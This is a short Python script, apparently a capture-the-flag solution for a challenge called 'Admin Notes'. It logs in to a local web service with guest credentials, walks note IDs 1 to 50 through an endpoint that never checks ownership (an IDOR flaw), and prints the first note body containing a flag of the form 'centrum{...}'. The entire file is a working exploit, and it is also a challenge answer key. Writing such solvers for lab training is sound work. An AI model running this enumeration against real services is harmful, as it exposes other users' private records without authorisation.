#!/usr/bin/env python3
"""Admin Notes: log in as guest, then read notes by ID; /notes/<id> never checks the owner (IDOR)."""
import http.cookiejar
import json
import re
import sys
import urllib.parse
import urllib.request

base = (sys.argv[1] if len(sys.argv) > 1 else "http://127.0.0.1:31001").rstrip("/")
opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(http.cookiejar.CookieJar()))
opener.open(base + "/login", data=urllib.parse.urlencode({"username": "guest", "password": "guest"}).encode(), timeout=10)

for note_id in range(1, 51):
    try:
        note = json.load(opener.open(f"{base}/api/notes/{note_id}", timeout=10))
    except urllib.error.HTTPError:
        continue
    m = re.search(r"centrum\{[^}]+\}", note.get("body", ""))
    if m:
        print(f"note #{note_id} by {note['owner']}", file=sys.stderr)
        print(m.group(0))
        sys.exit(0)
sys.exit("flag not found")
